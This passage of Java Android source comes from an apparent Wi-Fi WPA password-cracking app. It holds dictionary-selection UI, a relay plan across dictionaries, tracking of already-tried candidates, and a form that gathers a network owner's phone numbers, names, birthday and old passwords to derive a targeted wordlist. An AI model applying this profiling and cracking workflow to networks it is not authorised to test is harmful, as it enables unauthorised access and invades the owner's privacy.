                     * 出现过「…还没开始 · 未开始」），所以只有 BLOCKED / ERROR
                     * 这种「需要用户看一眼」的状态才追加。 */
                    final String extra =
                            plan.state == io.github.wlmosv_png.wpaforge.audit.DictPlan.State.IDLE
                                    ? "" : (" · " + io.github.wlmosv_png.wpaforge.audit
                                            .DictPlan.stateLabel(plan.state));
                    planSub = L.f("已启用 · 第 %d/%d 本 · 还没开始%s",
                            "Enabled · #%d/%d · not started%s",
                            plan.displayIndex(), plan.items.size(), extra);
                }
            }

            /* 点击去向按语义分：没建过 → 去建（picker）；已建（不论终态/是否启用）→ 管理页。
             * 管理页里有「启用这份计划」，所以"选上它"这件事不再需要绕回 picker。 */
            d.addIconItem(DictIcons.Kind.LIST,
                    L.s("多字典计划（按顺序接力）", "Multi-dictionary plan (relay)"),
                    planSub,
                    active,
                    dd -> {
                        if (!built) showPlanPicker();
                        else showPlanManager();
                    });
        }

        d.addItem(L.s("怎么选？看说明", "Which one? Read this"), dd -> showDictGuide());
        d.setNegative(L.s("关闭", "Close"), null);
        d.show();

        // 第一次进来先给一次说明 —— 用户提的问题本质就是"没人告诉我怎么来"
        if (!Prefs.dictGuideSeen(this)) {
            Prefs.setDictGuideSeen(this);
            showDictGuide();
        }
    }

    /**
     * 取"当前目标该用哪份线索"。
     *
     * 优先本目标档案；没有就从默认模板继承（**旧口令不继承**，见 ProfileStore.inherit）。
     * 返回的 fromTemplate 用来在界面和日志里显式说明"这不是本目标专用"。
     */
    /**
     * 当前目标键（**全应用唯一入口**）。
     *
     * 踩过的坑：保存和清空各算了一次 key，保存回退到 targetNet 算出来的键、
     * 清空直接用 SharedPreferences 里的值 —— 后者为空时去删 `unknown.seeds`，
     * 文件根本没删掉，用户看到的就是"清空了再打开内容还在"。
     * 现在只留这一个算法，并且算出来就写回去（自愈）。
     */
    private String currentTargetKey() {
        String key = Prefs.targetKey(this);
        if (key != null && !key.isEmpty()) return key;
        if (targetNet == null) return "";
        key = io.github.wlmosv_png.wpaforge.audit.TriedSet.targetKey(
                targetNet.bssid, targetNet.ssid);
        if (!key.isEmpty() && !"unknown".equals(key)) {
            Prefs.setTarget(this, targetNet.bssid, targetNet.ssid);   // 自愈：写回
        }
        return key;
    }

    private io.github.wlmosv_png.wpaforge.audit.ProfileStore.Pick profileForCurrentTarget() {
        return io.github.wlmosv_png.wpaforge.audit.ProfileStore.pick(this, currentTargetKey());
    }

    /** 本目标的已试集合（界面预览用；不存在就是空的） */
    private io.github.wlmosv_png.wpaforge.audit.TriedSet triedForCurrentTarget() {
        String key = currentTargetKey();
        if (key == null || key.isEmpty()) return new io.github.wlmosv_png.wpaforge.audit.TriedSet();
        return io.github.wlmosv_png.wpaforge.audit.TriedSet.load(
                io.github.wlmosv_png.wpaforge.audit.TriedSet.fileFor(this, key));
    }

    /** 换目标后重算"将跳过多少条" —— 否则显示的还是上一个目标的数字 */
    private void refreshSkippedForCurrentDict() {
        currentDictSkipped = countSkipped(currentDict);
        updateDictStatus();
    }

    /** 这份候选里有多少条本目标已经跑过（会显示在界面上） */
    private int countSkipped(java.util.List<Candidate> list) {
        if (list == null || list.isEmpty()) return 0;
        io.github.wlmosv_png.wpaforge.audit.TriedSet t = triedForCurrentTarget();
        if (t.size() == 0) return 0;
        int n = 0;
        for (Candidate c : list) if (t.contains(c.password)) n++;
        return n;
    }

    /** 来源代码 → 显示文案 */
    /**
     * 审计页的字典来源标签。
     *
     * <p>与 {@link #sourceLabel} 分开：字典来源为空时 {@code sourceLabel} 给的是
     * 「未选择」—— 那是给「破解页那行状态」用的措辞，放到字典快照的「来源」字段上
     * 会让人以为根本没选字典（真机实测：字典名明明写着「07 通用口令榜」，
     * 来源却显示「未选择」）。这里明确写「未记录」。
     */
    private String auditSourceLabel(String code) {
        if (code == null || code.isEmpty()) return L.s("未记录", "not recorded");
        return sourceLabel(code);
    }

    /**
     * 字典选择页顶部那行状态（1.9.112）。
     *
     * <h4>为什么是方法，而不是一段拼好的字符串</h4>
     * 用户原话：「跑字典的时候既然字典选择页面显示剩余多少，就应该同步状态，
     * 下面已经在跑 上面没变化也不行」。
     *
     * <p>数据源与破解页**完全同源**：{@link #liveQueueTask()}（队列是执行的真相）
     * → 没有活动任务时才是 {@code currentDictName} / {@link #dictCount()}。
     *
     * <p>进度只写「已完成 / 总条数 / 剩几条」这些**确定事实**，
     * 不写速率与剩余时间 —— 那两个数由进度卡按服务回调的原始值统一渲染，
     * 这里再算一遍就会出现「上面 3 分钟、下面 7 分钟」的第二口径。
     *
     * @param triedCount 本目标已试过的条数（弹窗打开时取一次，避免每秒读盘）
     */
    private String dictSourceHeaderText(int triedCount) {
        final io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task live = liveQueueTask();
        final String name = (live != null && live.dictName != null && !live.dictName.isEmpty())
                ? live.dictName
                : (currentDictName == null ? "" : currentDictName);
        final int dictTotal = dictCount();

        final StringBuilder sb = new StringBuilder();
        /* 计划模式下先说**执行方式**（1.9.113）。
         *
         * 否则顶部写着「当前: 定向派生 · B213 · 82 条」，而实际按计划跑的是
         * 另一本 —— 和「字典行显示单本、点进去是多字典」是同一类不一致。 */
        final io.github.wlmosv_png.wpaforge.audit.DictPlan onPlan =
                planModeActive() ? filePlan() : null;
        if (onPlan != null && !onPlan.items.isEmpty()) {
            io.github.wlmosv_png.wpaforge.audit.DictPlan.Item cur = onPlan.current();
            sb.append(L.f("当前: 多字典计划 · 第 %d/%d 本「%s」",
                    "Now: multi-dictionary plan · #%d/%d \"%s\"",
                    onPlan.displayIndex(), onPlan.items.size(),
                    cur == null ? "-" : cur.name));
        } else {
            sb.append(L.s("当前: ", "Now: "))
                    .append(name.isEmpty() ? L.s("未选择", "none") : name);
            if (dictTotal > 0) sb.append(" · ").append(dictTotal).append(L.s(" 条", " entries"));
        }

        if (live != null) {
            final int done = live.completedCount();
            final int total = live.dictSize > 0 ? live.dictSize : dictTotal;
            sb.append("\n");
            sb.append(live.state == io.github.wlmosv_png.wpaforge.audit.TaskQueue.State.PAUSED
                    ? L.s("已暂停", "paused") : L.s("正在跑", "running"));
            sb.append(L.s(" · 已完成 ", " \u00b7 done ")).append(done);
            if (total > 0) {
                final int left = Math.max(0, total - done);
                sb.append("/").append(total)
                        .append(L.s(" 条（剩 " + left + "）", " (" + left + " left)"));
            } else {
                sb.append(L.s(" 条", " entries"));
            }
        }

        /* 没选目标时 targetDisplayForPanel() 返回空串 —— 那就别写「本目标: 」，
         * 否则行尾挂一个没有宾语的标签。 */
        final String tgt = targetDisplayForPanel();
        if (!tgt.isEmpty()) {
            sb.append("\n").append(L.s("本目标: ", "This target: ")).append(tgt);
        }
        if (triedCount > 0) {
            sb.append(L.s(" · 已试过 " + triedCount + " 条（会自动跳过）",
                    " \u00b7 " + triedCount + " already tried (auto-skipped)"));
        }
        return sb.toString();
    }

    private String sourceLabel(String code) {
        if (SRC_PROFILE.equals(code)) return L.s("画像派生", "profile-derived");
        /* 1.9.112：**同一份字典只能有一个名字**。
         *
         * 真机截图（2026-12-20）：字典选择页顶部写「当前: 内置生成器 · 123 条」，
         * 同一屏里被勾选的那一行却叫「通用弱口令表 · 不看目标 · 123 条」——
         * 用户合理地以为那是两本不同的字典。
         *
         * 真相是同一个来源的两个名字：
         *   · DerivedDicts.generatorName()  -> "内置生成器"（也是磁盘上的文件名）
         *   · sourceLabel(SRC_GENERIC)      -> "通用弱口令表"（界面自造的第二名字）
         *
         * 归一到 generatorName()：它是**数据身份**（落盘文件名、CrackService
         * 重建判据都认它），界面对齐数据层。反过来改数据层要牵动
         * 文件分组、旧产物清理、老任务重建三条路径，风险大且没有收益。 */
        if (SRC_GENERIC.equals(code))
            return io.github.wlmosv_png.wpaforge.audit.DerivedDicts.generatorName();
        if (SRC_FILE.equals(code)) return L.s("字典文件", "dictionary file");
        return L.s("未选择", "none");
    }

    /**
     * 通用生成器条数（内容确定，缓存一次）。
     *
     * <p>2026-12-05：改为与 {@link #buildGenericDict(boolean)} 同一档位（lean）。
     * 之前这里算 quick() 的 336，而实际生成走的是同一档，所以数字是对的；
     * 现在生成改走 lean，这里必须跟着改 —— 否则界面报 336、实际只有 127，
     * 就是「显示的不是要跑的那本」这一类不一致。
     */
    private int genericDictSize() {
        if (genericDictCount <= 0) {
            genericDictCount = DictGenerator.lean(200000).build().size();
        }
        return genericDictCount;
    }

    /**
     * 「字典怎么选」说明。
     *
     * 关键是**顺序**：现在用户看到的是四个平级选项，不知道先干哪个。
     * 这里明确说"先填线索、再派生、没线索才用通用表"，并把代价摆出来。
     */
    private void showDictGuide() {
        io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("字典怎么选？", "How to choose"),
                        L.s("① 先填「已知密码线索」\n"
                                        + "手机号、生日、姓名拼音、门牌。这些东西任何词表里都没有，"
                                        + "填了就直接排在候选最前面。\n\n"
                                        + "② 再点「按目标派生」\n"
                                        + "它把线索和通用弱口令拼在一起，通常几十条、几分钟跑完。\n\n"
                                        + "③ 没有线索也行\n"
                                        + "那就点「"
                                        + io.github.wlmosv_png.wpaforge.audit.DerivedDicts
                                                .generatorName() + "」。但它有 "
                                        + genericDictSize() + " 条，"
                                        + io.github.wlmosv_png.wpaforge.audit.RateModel
                                                .estimateText(genericDictSize()) + "跑完。\n\n"
                                        + "④ 已经收集了字典文件\n"
                                        + "选「用自己的字典文件」，直接加载。",
                                "1) Fill in \"Known hints\" first\n"
                                        + "Phone, birthday, pinyin, floor. No wordlist has these, "
                                        + "and they go straight to the front of the queue.\n\n"
                                        + "2) Then tap \"Derive from target\"\n"
                                        + "It combines your hints with common weak lists \u2014 "
                                        + "usually a few dozen candidates, a few minutes.\n\n"
                                        + "3) No hints? That is fine\n"
                                        + "Use \""
                                        + io.github.wlmosv_png.wpaforge.audit.DerivedDicts
                                                .generatorName() + "\" \u2014 it has "
                                        + genericDictSize() + " entries, "
                                        + io.github.wlmosv_png.wpaforge.audit.RateModel
                                                .estimateText(genericDictSize()) + ".\n\n"
                                        + "4) Already have a wordlist file\n"
                                        + "Pick \"Use your own wordlist\" and load it directly."));
        d.setNegative(L.s("知道了", "Got it"), null);
        d.setPositive(L.s("去填线索", "Fill hints"), dd -> showSeedDialog());
        d.show();
    }

    /**
     * 「已知密码线索」录入（社会工程学画像）。
     *
     * 设计依据：CUPP(6.6k★) / elpscrk(964★) 这些主流工具都只问"关于这个人你知道什么"，
     * 然后把信息**互相组合**，而不是对某一串数字做变形。
     * 所以这里问的每一项，都是"人会真的写进密码里的东西"。
     *
     * 全部可留空；留空时派生行为与旧版本一致。
     * 只存本机私有 SP，日志与界面一律走掩码。
     */
    private void showSeedDialog() {
        /* 1.9.114：**打开对话框不改变跑法**。
         *
         * 旧实现在这里就把 usePlanMode 置 false —— 用户只是点开看看「线索」，
         * 甚至什么都没填就关掉，跑法已经被切掉了，而队列里的计划任务还暂停着。
         * 选择动作的副作用必须发生在**真正应用**那一刻（见 adoptSingleDictMode）。 */
        final String key = currentTargetKey();
        final io.github.wlmosv_png.wpaforge.audit.ProfileStore.Pick pick = profileForCurrentTarget();
        final io.github.wlmosv_png.wpaforge.audit.SeedModel cur = pick.seeds;

        /* 档案状态必须如实说明（2026-12-04，P0）。
         *
         * 旧实现只看 {@code hasOwn}，从不看 {@code status} —— 于是
         * Keystore 失效 / 密文损坏 / 换机还原后，用户看到的是
         * 「还没填过。填进去的会排在候选最前面。」
         * 他一旦点保存，就会用新密钥覆盖掉那份其实还能找回的旧密文，
         * 且从头到尾不知道自己曾经填过。
         *
         * ProfileStore 的数据层是正确的（返回 DECRYPT_FAILED 且 seeds==null），
         * 是 UI 把状态丢了。现在逐状态给话。 */
        String origin;
        if (pick.broken()) {
            origin = L.s("这份档案读不出来（可能是加密密钥已失效、文件损坏，"
                            + "或从别的设备还原过来）。\n"
                            + "下面显示的是空表单。直接保存会覆盖原档案且无法恢复；"
                            + "如果不需要它，可以点「清空本目标」。",
                    "This profile cannot be read (the encryption key may be gone, "
                            + "the file may be corrupt, or it was restored from another "
                            + "device).\nThe form below is empty. Saving will overwrite the "
                            + "original and it cannot be recovered; if you don't need it, "
                            + "use \"Clear this target\".");
        } else if (pick.hasOwn && cur.isEmpty()) {
            origin = L.s("这个网标记为「不用线索」。", "Marked as \"no hints\" for this network.");
        } else if (pick.hasOwn) {
            origin = L.s("只对下面这个网生效。", "Only applies to the network at the bottom.");
        } else {
            origin = L.s("还没填过。填进去的会排在候选最前面。",
                    "Empty for now. What you fill in goes to the front of the queue.");
        }

        io.github.wlmosv_png.wpaforge.ui.NetDialog d =
                new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                        L.s("已知密码线索", "Known password hints"),
                        origin + "\n" + L.s("只存本机、不联网、不上传。",
                                "Stored on device only, never uploaded."));

        final android.widget.EditText phone = d.addField(
                L.s("手机号（最多 4 个，逗号分开）", "Phone number(s), max 4, comma separated"),
                L.s("13812345678,13987654321", "13812345678,13987654321"),
                joinComma(cur.phones));
        final android.widget.EditText names = d.addField(
                L.s("姓名拼音（最多 4 个）", "Name pinyin (max 4)"),
                L.s("zhangwei,xiaobao", "zhangwei,xiaobao"),
                joinComma(cur.names));
        final android.widget.EditText bday = d.addField(
                L.s("生日", "Birthday"),
                L.s("19900101 / 900101 / 0101", "19900101 / 900101 / 0101"),
                cur.birthday);
        /* 生日格式必须写清（P0-4）。
         *
         * 旧实现把 6 位当 YYMMDD 补 "19"，于是填 '199001'（想表达 1990 年 1 月）
         * 会得到 '19199001'；9 位、13 月、2 月 30 日也一律放行。
         * 现在派生层做严格校验（非法即一条都不产出），这里提前把规则说出来，
         * 让用户在保存前就知道什么格式会被接受。 */
        d.addHint(io.github.wlmosv_png.wpaforge.audit.SeedModel.birthdayHint());
        final android.widget.EditText house = d.addField(
                L.s("门牌 / 楼层 / 房间号", "House / floor / room no."),
                L.s("802", "802"),
                cur.houseNo);
        final android.widget.EditText landline = d.addField(
                L.s("宽带账号 / 固话", "Broadband account / landline"),
                L.s("02512345678", "02512345678"),
                cur.landline);
        final android.widget.EditText oldPw = d.addField(
                L.s("这个网以前用过的口令", "This network's previous password"),
                L.s("zhangwei2019", "zhangwei2019"),
                cur.oldPassword);
        final android.widget.EditText custom = d.addField(
                L.s("其他常出现的词（逗号分开）", "Other words you'd expect, comma separated"),
                L.s("woaini520,taobao", "woaini520,taobao"),
                joinComma(cur.customs));
        d.addHint(L.s("留空即只按通用弱口令+中文高频派生。",
                "Leave blank to derive from common + Chinese weak lists only."));

        /* SSID 派生开关（2026-12-04，P0 修）
         *
         * 旧实现用 {@code d.addItem(...)} —— 而 NetDialog.addItem 的回调
         * 结束时会无条件 {@code dialog.dismiss()}。于是：
         * 用户点一下"SSID 派生：关"，整张线索表（7 个输入框）被关掉、
         * 已输入内容全部丢弃，而且那行 {@code setText} 永远看不见。
         *
         * 现在改用 {@link io.github.wlmosv_png.wpaforge.ui.NetDialog#addItemKeepOpen}
         * —— 它本来就是为"表单内联开关"准备的 API，此前 0 调用。 */
        final boolean[] ssidOn = {cur.useSsid};
        final android.widget.TextView[] ssidRow = new android.widget.TextView[1];
        ssidRow[0] = d.addItemKeepOpen(ssidToggleLabel(ssidOn[0]), dd -> {
            ssidOn[0] = !ssidOn[0];
            ssidRow[0].setText(ssidToggleLabel(ssidOn[0]));
        });

        // 在编辑哪个网写在**底部**小字里：它是必要信息（否则不知道改的是谁的档案），
        // 但不该抢顶部的位置 —— 用户明确说过不希望在标题那行看到 wifi 名字。
        if (!targetDisplayForPanel().isEmpty()) {
            d.addHint(L.s("正在编辑: ", "Editing: ") + targetDisplayForPanel());
        }

        d.setNegative(L.s("清空本目标", "Clear this target"), dd -> {
            String k = key == null || key.isEmpty() ? currentTargetKey() : key;
            if (!io.github.wlmosv_png.wpaforge.audit.ProfileStore.clearTarget(this, k)) {
                appendStream(L.s("清空失败：写入受阻，线索可能仍然存在。",
                        "Clear failed: the write did not go through; hints may still be there."));
                updateDictStatus();
                return;
            }
            appendStream(L.s("已清空本目标的线索（这个网不会再自动套用任何内容）。",
                    "Cleared hints for this target (nothing will be auto-filled here again)."));
            updateDictStatus();
        });
        /* 覆盖不可读档案必须二次确认（2026-12-04）。
         *
         * 保存会用当前 Keystore 密钥重新封装并原子覆盖旧密文 ——
         * 对 DECRYPT_FAILED / CORRUPT 的档案来说这是不可逆的数据销毁。
         * 确认后才真正进入下面的保存流程（用 doSave 复用同一份逻辑）。 */
        final Runnable doSave = () -> {
            /* 生日先校验：非法格式**不静默修正、也不静默丢弃**（P0-4）。
             *
             * 旧实现把任何数字串截断/前补后当成日期，产出一条看起来合法但错的候选。
             * 现在非法输入直接拒绝保存，并说明为什么不接受 —— 用户能改对，
             * 而不是带着一条错候选去跑几十分钟。 */
            String bdayRaw = bday.getText().toString().trim();
            if (!io.github.wlmosv_png.wpaforge.audit.SeedModel.birthdayAcceptable(bdayRaw)) {
                appendStream(L.s("生日未接受：", "Birthday not accepted: ")
                        + io.github.wlmosv_png.wpaforge.audit.SeedModel.birthdayHint());
                appendStream(L.s("线索未保存。请修正生日后重试（或留空）。",
                        "Hints not saved. Fix the birthday, or leave it empty."));
                return;
            }
            final io.github.wlmosv_png.wpaforge.audit.SeedFormResult form =
                    readSeedForm(phone, names, bday, house, landline, oldPw, custom, ssidOn[0]);
            final io.github.wlmosv_png.wpaforge.audit.SeedModel m = form.model;
            /* 拒绝项必须让用户看见（2026-12-05 定向派生整改）。
             *
             * 旧实现忽略 addPhone/addName/addCustom 的返回值 ——
             * 4 个手机号里 3 个格式不对时，界面毫无提示，
             * 用户会以为系统已按 4 个号派生。
             *
             * 现在**先报拒绝**再继续保存：他有权知道哪些没被采纳。 */
            if (form.hasRejected()) {
                appendStream(L.s("有 " + form.rejectedCount() + " 项输入无法识别，已忽略：",
                        form.rejectedCount() + " input(s) could not be parsed and were ignored:"));
                for (io.github.wlmosv_png.wpaforge.audit.SeedFormResult.Rejected r
                        : form.rejected) {
                    appendStream("  · " + r.line());
                }
            }
            final String k = key == null || key.isEmpty() ? currentTargetKey() : key;
            /* 保存结果必须如实上报（P0-1）。
             *
             * 旧实现忽略返回值 —— 加密通道不可用时 saveTarget 返回 FAILED_ENCRYPT
             * 且**没有写任何东西**，但界面照样打「线索已保存」。
             * 用户以为存上了，下次打开是空的；更糟的是他以为敏感信息已经落盘受保护。
             * 所以这里先判结果：失败就明确说失败 + 说明为什么，且**不再继续**往下
             * 展示「按线索可生成 N 条」—— 那个 N 是基于内存里的 m 算的，
             * 会让人误以为已经存好了。 */
            io.github.wlmosv_png.wpaforge.audit.ProfileStore.SaveResult sr =
                    io.github.wlmosv_png.wpaforge.audit.ProfileStore.saveTarget(this, k, m);
            if (!sr.ok()) {
                appendStream(L.s("线索未保存：", "Hints NOT saved: ")
                        + describeSaveFailure(sr));
                if (sr == io.github.wlmosv_png.wpaforge.audit.ProfileStore.SaveResult.FAILED_ENCRYPT) {
                    appendStream(L.s("本机加密通道不可用（Keystore 未就绪）。"
                                    + "为避免明文落盘，本次没有写入任何内容。"
                                    + "可稍后重试，或重启应用后再保存。",
                            "The on-device encryption channel is unavailable (Keystore not ready). "
                                    + "Nothing was written, to avoid storing plaintext. "
                                    + "Retry later, or restart the app and save again."));
                }
                updateDictStatus();
                return;
            }

            io.github.wlmosv_png.wpaforge.audit.TriedSet tried = triedForCurrentTarget();
            io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder.Result probe =
                    io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder.build(
                            targetNet == null
                                    ? new io.github.wlmosv_png.wpaforge.core.NetRecord(
                                            "sample", "00:00:00:00:00:00", -60, 2432,
                                            io.github.wlmosv_png.wpaforge.core.NetRecord.Security.WPA2,
                                            false, "")
                                    : targetNet,
                            Prefs.deriveBudget(this),
                            null, m, io.github.wlmosv_png.wpaforge.audit.CnHot.load(this));
            int skipped = 0;
            for (Candidate c : probe.candidates) if (tried.contains(c.password)) skipped++;

            appendStream(m.isEmpty()
                    ? L.s("线索已清空", "Hints cleared")
                    : L.f("线索已保存 %d 项: %s", "Saved %d hint(s): %s", m.count(), m.masked()));
            /* 条数必须**拆开说**（P1-4）。
             *
             * 只报一个总数会掩盖构成：实测「4 手机+4 姓名+生日+门牌+宽带+旧口令+
             * 自由词」时 55 条画像里事实只有 20 条，其余是系统拼/加的。
             * 用户有权知道「这里面有多少是我给的、多少是软件猜的」。 */
            /* 「你填的事实」必须**逐字等于**用户输入（2026-12-04）。
             * 旧口径用 isUserFact()（tier==VALUE），但 VALUE 层里有一半是
             * SeedDeriver 生成的派生形态（00138000 / Zhangwei / 88889999），
             * 把它们算成"用户填的"就是新的撒谎。 */
            java.util.List<String> rawInputs = m.rawValues();
            int facts = 0, spec = 0;
            for (Candidate c : probe.candidates) {
                if (c.isExactUserInput(rawInputs)) facts++;
                else if (c.isSpeculative()) spec++;
            }
            appendStream(L.f("按线索可生成 %d 条候选（预算 %d）：其中你填的事实 %d 条，"
                            + "系统拼/加 %d 条，其余为内置弱口令",
                    "%d candidates from hints (budget %d): %d from your input, "
                            + "%d combined/appended by the app, the rest built-in",
                    probe.candidates.size(), Prefs.deriveBudget(this), facts, spec));
            if (skipped > 0) {
                appendStream(L.f("其中 %d 条本目标已试过，跑的时候会自动跳过。",
                        "%d already tried on this target \u2014 skipped automatically.", skipped));
            }
            if (!m.isEmpty()) {
                appendStream(L.s("线索已变，请重新「按目标派生」后入队。",
                        "Hints changed \u2014 derive again before queueing."));
            }
            updateDictStatus();
        };

        d.setPositive(L.s("保存", "Save"), dd -> {
            if (!pick.broken()) { doSave.run(); return; }
            /* U-03 统一（2026-12-05）：系统 AlertDialog → NetDialog。
             * 覆盖不可逆，用 setDanger 表达风险。 */
            final io.github.wlmosv_png.wpaforge.ui.NetDialog od =
                    new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                            L.s("覆盖无法读取的档案？", "Overwrite the unreadable profile?"),
                            L.s("原档案读不出来（密钥失效或文件损坏）。"
                                            + "继续保存会把它覆盖掉，之后再也找不回来。",
                                    "The existing profile cannot be read (key lost or file "
                                            + "corrupt). Saving will overwrite it permanently."));
            od.setNegative(L.s("取消", "Cancel"), null);
            od.setDanger(L.s("仍然覆盖", "Overwrite anyway"), od1 -> doSave.run());
            od.show();
        });
        d.show();
    }

    /**
     * 保存失败原因 → 人能看懂的一句话。
     *
     * <p>为什么逐项列：笼统的「保存失败」会让用户反复重试同一个注定失败的动作。
     * 这里每一种都对应一个不同的处置方向（等 Keystore / 清空间 / 修路径）。
     */
    private String describeSaveFailure(
            io.github.wlmosv_png.wpaforge.audit.ProfileStore.SaveResult r) {
        switch (r) {
            case FAILED_ENCRYPT:
                return L.s("加密通道不可用（没有写入任何内容）",
                        "encryption unavailable (nothing was written)");
            case FAILED_WRITE:
                return L.s("写临时文件失败（可能是存储空间不足）",
                        "could not write the temp file (storage may be full)");
            case FAILED_SYNC:
                return L.s("落盘同步失败（数据未确认写入）",
                        "sync to disk failed (write not confirmed)");
            case FAILED_VALIDATION:
                return L.s("写后回读校验不通过（内容对不上，已保留原档案）",
                        "post-write verification failed (original kept)");
            case FAILED_MOVE:
                return L.s("原子替换失败（原档案保持不变）",
                        "atomic replace failed (original kept)");
            case TARGET_NOT_REGULAR:
                return L.s("目标路径不是普通文件", "target path is not a regular file");
            default:
                return L.s("未知错误（原档案保持不变）", "unknown error (original kept)");
        }
    }

    /**
     * 把表单读成 {@link io.github.wlmosv_png.wpaforge.audit.SeedFormResult}
     * （2026-12-05 定向派生整改：**收集拒绝项，不再静默丢弃**）。
     *
     * <p>旧实现逐个调 {@code addPhone/addName/addCustom} 却忽略返回值 ——
     * 用户填 4 个手机号其中 3 个格式不对时，界面毫无提示，
     * 他会以为系统已经按 4 个号派生了。
     *
     * <p>现在每一项被拒都带上「字段 + 原文 + 原因」，由调用方弹窗列出。
     */
    private static io.github.wlmosv_png.wpaforge.audit.SeedFormResult readSeedForm(
            android.widget.EditText phone, android.widget.EditText names,
            android.widget.EditText bday, android.widget.EditText house,
            android.widget.EditText landline, android.widget.EditText oldPw,
            android.widget.EditText custom, boolean useSsid) {
        io.github.wlmosv_png.wpaforge.audit.SeedModel m =
                new io.github.wlmosv_png.wpaforge.audit.SeedModel();
        java.util.List<io.github.wlmosv_png.wpaforge.audit.SeedFormResult.Rejected> rej =
                new java.util.ArrayList<>();

        for (String p : splitComma(phone.getText().toString())) {
            if (!io.github.wlmosv_png.wpaforge.audit.SeedModel.addPhone(m, p)) {
                /* 区分「重复」与「格式不对」—— 两者都是拒绝，但原因不同，
                 * 用户看到「已填过」和「格式不对」的反应完全不一样。 */
                String digits = io.github.wlmosv_png.wpaforge.audit.SeedModel
                        .digits(p);
                boolean dup = m.phones.contains(digits);
                rej.add(new io.github.wlmosv_png.wpaforge.audit.SeedFormResult.Rejected(
                        "手机号", "Phone", p,
                        dup ? "与已填的重复，已忽略" : "需 11 位大陆手机号（纯数字、以 1 开头）",
                        dup ? "duplicate of an entry already added" :
                                "needs an 11-digit mainland number (digits only, starting with 1)"));
            }
        }
        for (String n : splitComma(names.getText().toString())) {
            if (!io.github.wlmosv_png.wpaforge.audit.SeedModel.addName(m, n)) {
                boolean dup = m.names.contains(n.toLowerCase(java.util.Locale.ROOT)
                        .replaceAll("[^a-z]", ""));
                rej.add(new io.github.wlmosv_png.wpaforge.audit.SeedFormResult.Rejected(
                        "姓名拼音", "Pinyin name", n,
                        dup ? "与已填的重复，已忽略" : "只接受拼音字母（不支持中文，2~24 位）",
                        dup ? "duplicate of an entry already added" :
                                "letters only (Chinese not supported, 2-24 chars)"));
            }
        }
        m.birthday = bday.getText().toString().trim();
        m.houseNo = house.getText().toString().trim();
        m.landline = landline.getText().toString().trim();
        m.oldPassword = oldPw.getText().toString().trim();
        for (String c : splitComma(custom.getText().toString())) {
            if (!io.github.wlmosv_png.wpaforge.audit.SeedModel.addCustom(m, c)) {
                boolean dup = m.customs.contains(c.trim());
                rej.add(new io.github.wlmosv_png.wpaforge.audit.SeedFormResult.Rejected(
                        "自由词", "Free word", c,
                        dup ? "与已填的重复，已忽略" : "最多 8 条，每条不超过 32 字符",
                        dup ? "duplicate of an entry already added" :
                                "max 8 entries, each at most 32 characters"));
            }
        }
        m.useSsid = useSsid;
        return new io.github.wlmosv_png.wpaforge.audit.SeedFormResult(m, rej);
    }

    private static String ssidToggleLabel(boolean on) {
        return on
                ? L.s("SSID 派生：开（默认关，实测无贡献）", "SSID derivation: ON (off by default)")
                : L.s("SSID 派生：关（默认）", "SSID derivation: OFF (default)");
    }

    private static String joinComma(java.util.List<String> list) {
        if (list == null || list.isEmpty()) return "";
        return android.text.TextUtils.join(",", list);
    }

    /** 逗号 / 顿号 / 分号 / 空白都当分隔符 —— 国内输入法下这几种都会出现 */
    private static java.util.List<String> splitComma(String s) {
        java.util.List<String> out = new java.util.ArrayList<>();
        if (s == null) return out;
        for (String x : s.split("[,，、;；\\s]+")) {
            String v = x.trim();
            if (!v.isEmpty()) out.add(v);
        }
        return out;
    }

    /**
     * 按目标 SSID 现场派生候选。
     *
     * 先落盘再设为当前字典 —— 服务进程只认 dictPath，
     * 不落地会出现「候选显示正常但一跑就秒结束」。
     */
    private void deriveFromTarget() {
        deriveFromTarget(false);
    }

    private void deriveFromTarget(final boolean toAudit) {
        /* 1.9.114：开头不切跑法。派生可能失败、用户可能中途取消 ——
         * 那时不该产生任何影响。交接统一在应用成功后做（见下方 epoch 判断）。 */
        if (targetNet == null) {
            Toast.makeText(this, L.s("请先选择目标网络",
                    "Select a target network first"), Toast.LENGTH_SHORT).show();
            return;
        }
        final String ssid = targetNet.ssid;
        // 线索在**点击那一刻**读一次并固定下来：线程里再读就可能与入队时不一致。
        // 取的是**本目标**的档案（没有就从默认模板继承，旧口令不继承）。
        final io.github.wlmosv_png.wpaforge.audit.SeedModel seeds = profileForCurrentTarget().seeds;
        final io.github.wlmosv_png.wpaforge.audit.TriedSet tried = triedForCurrentTarget();
        dictReport(toAudit, io.github.wlmosv_png.wpaforge.audit.RunLog.Kind.INFO,
                L.f("正在按 SSID「%s」生成定向载荷...",
                        "Deriving candidates from SSID \"%s\"...", ssid),
                seeds.isEmpty() ? null
                        : L.f("线索: %d 项（%s）", "Hints: %d item(s) (%s)",
                              seeds.count(), seeds.masked()));
        /* 并发守卫（2026-12-04）：连点两次会并发写同一个文件。
         * 旧实现每次点击都新起线程，两条线程各自 purgeSameGroup + 截断写同一路径，
         * 落盘文件可能比 currentDict.size() 短，界面显示 N 条、实际只跑到 <N 条。 */
        if (deriving) {
            Toast.makeText(this, L.s("正在派生，请稍候", "Already deriving, please wait"),
                    Toast.LENGTH_SHORT).show();
            return;
        }
        deriving = true;
        final long epochAtStart = dictEpoch;
        new Thread(() -> {
          /* 线程必须自己兜异常（2026-12-04）：
           * 旧实现整段 lambda 无 try/catch，任何 Throwable（OOM / 文件名过长 /
           * 磁盘异常）会让线程静默死亡，UI 停在"正在生成"，用户反复点击。 */
          try {
            final io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder.Result r =
                    io.github.wlmosv_png.wpaforge.audit.TargetDictBuilder.build(targetNet,
                            Prefs.deriveBudget(this),
                            io.github.wlmosv_png.wpaforge.scan.OuiLookup.vendor(this, targetNet.bssid),
                            seeds, io.github.wlmosv_png.wpaforge.audit.CnHot.load(this));
            // 文件名带线索指纹：换了线索再派生就不会撞上旧文件，
            // 服务端续跑也不会拿到错位的那一份
            // 落盘前剔掉本目标已试过的：这样落盘文件本身就不含重复，
            // 换字典/重跑时不会又把它们跑一遍（服务侧还会再兜一次底）。
